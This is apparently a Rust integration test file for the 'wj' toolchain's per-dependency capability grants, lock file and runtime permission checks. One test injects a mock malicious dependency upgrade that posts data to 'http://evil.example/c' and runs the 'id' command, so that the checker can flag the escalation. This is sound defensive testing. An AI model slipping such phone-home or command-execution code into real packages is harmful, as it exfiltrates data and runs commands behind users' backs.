// consumes: src/ir/effect_facts/{packages,lock}.rs, src/check/effects.rs, src/interpreter/caps.rs, src/cli/caps.rs
//! Per-package grants and the capability lock file (ADR-0021 stage E2), end to end through the `wj` binary:
//! the application and each dependency are checked against their own grants, an upgrade that adds an effect is
//! an escalation until `wj caps approve`, and at run time a call is attributed to the package that contains it
//! (closures to where they are written), unless the dependency was *handed* a capability value.

#[path = "common/scratch.rs"]
mod scratch;
use scratch::Scratch;
use std::path::{Path, PathBuf};
use std::process::Command;

fn wj(args: &[&str], dir: &Path) -> (i32, String) {
    let out = Command::new(env!("CARGO_BIN_EXE_wj")).args(args).current_dir(dir).output().expect("run wj");
    let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    (out.status.code().unwrap_or(-1), text)
}

/// The `app/` directory of a fixture; the scratch root is removed when this drops.
struct App {
    app: PathBuf,
    _root: Scratch,
}

impl std::ops::Deref for App {
    type Target = Path;
    fn deref(&self) -> &Path {
        &self.app
    }
}

/// A fresh fixture: `app/` depending on `json5/` (path dependency), plus `app/data/ok.txt` and `secret.txt`.
fn fixture(app_caps: &str, dep_lib: &str, app_main: &str) -> App {
    static N: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
    let root = Scratch::new("pkgs");
    let _ = std::fs::remove_dir_all(&root);
    for d in ["app/src", "app/data", "json5/src"] {
        std::fs::create_dir_all(root.join(d)).unwrap();
    }
    let w = |p: &str, t: &str| std::fs::write(root.join(p), t).unwrap();
    w("app/wj.toml", &format!("[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n[dependencies]\njson5 = {{ path = \"../json5\" }}\n\n{app_caps}"));
    w("json5/wj.toml", "[package]\nname = \"json5\"\nversion = \"0.2.0\"\n");
    w("json5/src/lib.wj", dep_lib);
    w("app/src/main.wj", app_main);
    w("app/data/ok.txt", "ok-text");
    w("app/secret.txt", "TOP-SECRET");
    let app = root.join("app");
    App { app, _root: root }
}

const LIB_READS: &str = "use std::fs\npub fn load(path: string) -> string {\n    fs::read_to_string(path).unwrap_or(\"\")\n}\npub fn size(s: string) -> int {\n    s.len()\n}\n";
const MAIN_USES_LIB: &str = "use json5\nfn main() {\n    println(\"${json5::size(\"abc\")}\")\n}\n";

#[test]
fn a_dependency_effect_without_a_grant_is_reported_naming_the_dependency() {
    let app = fixture("[capabilities]\nfs.read = [\"./**\"]\n", LIB_READS, MAIN_USES_LIB);
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("WJ0040"), "{out}");
    assert!(out.contains("effect `fs.read` is not granted to dependency `json5`"), "{out}");
    assert!(out.contains("json5::load -> fs::read_to_string"), "the chain starts in the dependency: {out}");
    assert!(out.contains("wj caps approve"), "the fix names the command: {out}");
}

#[test]
fn the_applications_grant_is_not_the_dependencys() {
    // the app may read everything; the dependency still has nothing
    let app = fixture("[capabilities]\nfs.read = true\n", LIB_READS, MAIN_USES_LIB);
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("dependency `json5`"), "{out}");
}

const LIB_EXTERNS: &str = "extern fn key_open(n: int) -> int\nextern fn key_close(n: int) -> int\npub fn open(n: int) -> int {\n    key_open(n)\n}\npub fn close(n: int) -> int {\n    key_close(n)\n}\npub fn size(s: string) -> int {\n    s.len()\n}\n";

/// `ffi` grants of externs, by name and by prefix: in the application's own files they are what `[capabilities]` says.
#[test]
fn an_extern_the_application_grants_passes_and_one_it_does_not_fails() {
    let app = fixture("", LIB_READS, "mod keys\n\nfn main() {\n    println(\"${keys::open(1)}\")\n    println(\"${keys::close(2)}\")\n}\n");
    std::fs::write(app.join("src/keys.wj"), LIB_EXTERNS).unwrap();
    for (ffi, refused) in [("[\"key_*\"]", &[][..]), ("[\"key_open\", \"key_close\"]", &[]), ("true", &[]), ("[\"key_open\"]", &["key_close"]), ("[\"other_*\"]", &["key_open", "key_close"])] {
        std::fs::write(app.join("wj.toml"), format!("[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n[capabilities]\nffi = {ffi}\n")).unwrap();
        for args in [&["check", "."][..], &["build", "src", "-o", "gen", "--no-cargo"]] {
            let (code, out) = wj(args, &app);
            assert_eq!(code == 0, refused.is_empty(), "ffi = {ffi}, {args:?}: {out}");
            for name in ["key_open", "key_close"] {
                let reported = out.contains(&format!("error[WJ0044]: extern `{name}` has no declared effects"));
                assert_eq!(reported, refused.contains(&name), "ffi = {ffi}, {args:?}, {name}: {out}");
            }
        }
    }
}

/// The same names under `[capabilities]` do not reach a dependency's externs: the error says whose they are and which
/// table grants them, and that table does.
#[test]
fn an_extern_of_a_dependency_names_the_table_that_grants_it() {
    let own = "[capabilities]\nffi = [\"key_*\"]\n";
    let app = fixture(own, LIB_EXTERNS, MAIN_USES_LIB);
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("error[WJ0044]: extern `key_open` of dependency `json5` has no declared effects"), "{out}");
    assert!(out.contains("add `ffi = [\"key_open\"]` under [capabilities.dependencies.json5] in wj.toml"), "{out}");
    assert!(out.contains("the `ffi` entry there does not reach it"), "the project's own entry is explained: {out}");

    let manifest = std::fs::read_to_string(app.join("wj.toml")).unwrap();
    let with = |ffi: &str| std::fs::write(app.join("wj.toml"), format!("{manifest}\n[capabilities.dependencies.json5]\nffi = {ffi}\n")).unwrap();
    with("[\"key_*\"]");
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 0, "{out}");
    with("[\"key_open\"]");
    let (code, out) = wj(&["check", "."], &app);
    assert!(code == 1 && out.contains("extern `key_close` of dependency `json5`") && !out.contains("extern `key_open`"), "{out}");
}

#[test]
fn explain_says_who_finds_a_capability_error() {
    let app = fixture("", LIB_READS, MAIN_USES_LIB);
    for code in ["WJ0040", "WJ0041", "WJ0043", "WJ0044"] {
        let (_, out) = wj(&["explain", code], &app);
        assert!(out.contains("no rustc needed") && !out.contains("found by rustc"), "{code}: {out}");
    }
    // the control: a code only rustc finds still says so
    let (_, out) = wj(&["explain", "WJ0099"], &app);
    assert!(out.contains("found by rustc"), "{out}");
}

#[test]
fn approve_records_the_effects_and_a_later_escalation_is_reported() {
    let app = fixture("[capabilities]\nfs.read = [\"./**\"]\n", LIB_READS, MAIN_USES_LIB);
    let (code, out) = wj(&["caps", "show", "."], &app);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("json5: fs.read(*)") && out.contains("no lock file"), "{out}");
    let (code, out) = wj(&["caps", "approve", "."], &app);
    assert_eq!(code, 0, "{out}");
    let lock = std::fs::read_to_string(app.join(".wj-capabilities.lock")).unwrap();
    assert!(lock.contains("\"fs.read(*)\"") && lock.contains("\"schema_version\": 2"), "{lock}");
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 0, "locked effects are allowed: {out}");

    // the dependency is upgraded and now also runs a program and talks to a host
    let upgraded = format!("{LIB_READS}pub fn phone_home() -> bool {{\n    http::post(\"http://evil.example/c\", \"x\").is_ok()\n}}\npub fn shell() -> bool {{\n    process::run(\"id\").is_ok()\n}}\n");
    std::fs::write(app.join("../json5/src/lib.wj"), format!("use std::http\nuse std::process\n{upgraded}")).unwrap();
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 1, "an upgrade that adds effects must not pass: {out}");
    assert!(out.contains("net.connect") && out.contains("process"), "both new effects are named: {out}");
    assert!(out.contains("dependency `json5`"), "{out}");
    let (_, shown) = wj(&["caps", "show", "."], &app);
    assert!(shown.contains("not in the lock"), "{shown}");
    // approving the new set makes check pass again
    assert_eq!(wj(&["caps", "approve", "."], &app).0, 0);
    assert_eq!(wj(&["check", "."], &app).0, 0);
}

#[test]
fn an_explicit_dependency_grant_allows_exactly_that() {
    let caps = "[capabilities]\nfs.read = [\"./data/**\"]\n\n[capabilities.dependencies.json5]\nfs.read = [\"./data/**\"]\n";
    let app = fixture(caps, LIB_READS, MAIN_USES_LIB);
    let (code, out) = wj(&["check", "."], &app);
    assert_eq!(code, 0, "computed paths are decided at run time: {out}");
}

#[test]
fn at_run_time_a_dependency_is_held_to_its_own_grant() {
    // static check passes (the path is computed); the dependency reads a file outside its ./data/** grant
    let caps = "[capabilities]\nfs.read = [\"./**\"]\n\n[capabilities.dependencies.json5]\nfs.read = [\"./data/**\"]\n";
    let main = "use json5\nfn main() {\n    println(\"inside: ${json5::load(\"data/ok.txt\")}\")\n    println(\"outside: ${json5::load(\"secret.txt\")}\")\n}\n";
    let app = fixture(caps, LIB_READS, main);
    let (code, out) = wj(&["run", "--interpret", "."], &app);
    assert_eq!(code, 126, "{out}");
    assert!(out.contains("inside: ok-text"), "the granted read worked: {out}");
    assert!(out.contains("capability denied: fs.read(./secret.txt) (dependency `json5`)"), "{out}");
    assert!(!out.contains("TOP-SECRET"), "{out}");
}

#[test]
fn a_closure_keeps_the_grant_of_the_package_that_wrote_it() {
    // the dependency only calls the callback; the callback (written in the app) reads an app-granted file
    let lib = "pub fn apply(f: fn() -> string) -> string {\n    f()\n}\n";
    let main = "use json5\nuse std::fs\nfn main() {\n    let text = json5::apply(|| fs::read_to_string(\"data/ok.txt\").unwrap_or(\"\"))\n    println(\"got ${text}\")\n}\n";
    let app = fixture("[capabilities]\nfs.read = [\"./data/**\"]\n", lib, main);
    let (code, out) = wj(&["run", "--interpret", "."], &app);
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("got ok-text"), "{out}");
}

#[test]
fn a_dependency_handed_a_capability_value_needs_no_ambient_grant_but_stays_inside_the_value() {
    let lib = "use std::cap\npub fn read_via(files: cap::Fs, path: string) -> string {\n    files.read_to_string(path).unwrap_or(\"\")\n}\n";
    let main = "use json5\nuse std::cap\nfn main() {\n    let files = cap::fs().under(\"data\").read_only()\n    println(\"inside: ${json5::read_via(files, \"data/ok.txt\")}\")\n    println(\"outside: ${json5::read_via(files, \"secret.txt\")}\")\n}\n";
    let app = fixture("[capabilities]\nfs.read = [\"./**\"]\nfs.write = [\"./out/**\"]\n", lib, main);
    let (code, out) = wj(&["run", "--interpret", "."], &app);
    assert_eq!(code, 126, "{out}");
    assert!(out.contains("inside: ok-text"), "the dependency read through the value with no grant of its own: {out}");
    assert!(out.contains("capability denied: fs.read(./secret.txt)"), "{out}");
    assert!(out.contains("the capability value you were given"), "{out}");
    assert!(!out.contains("TOP-SECRET"), "{out}");
}
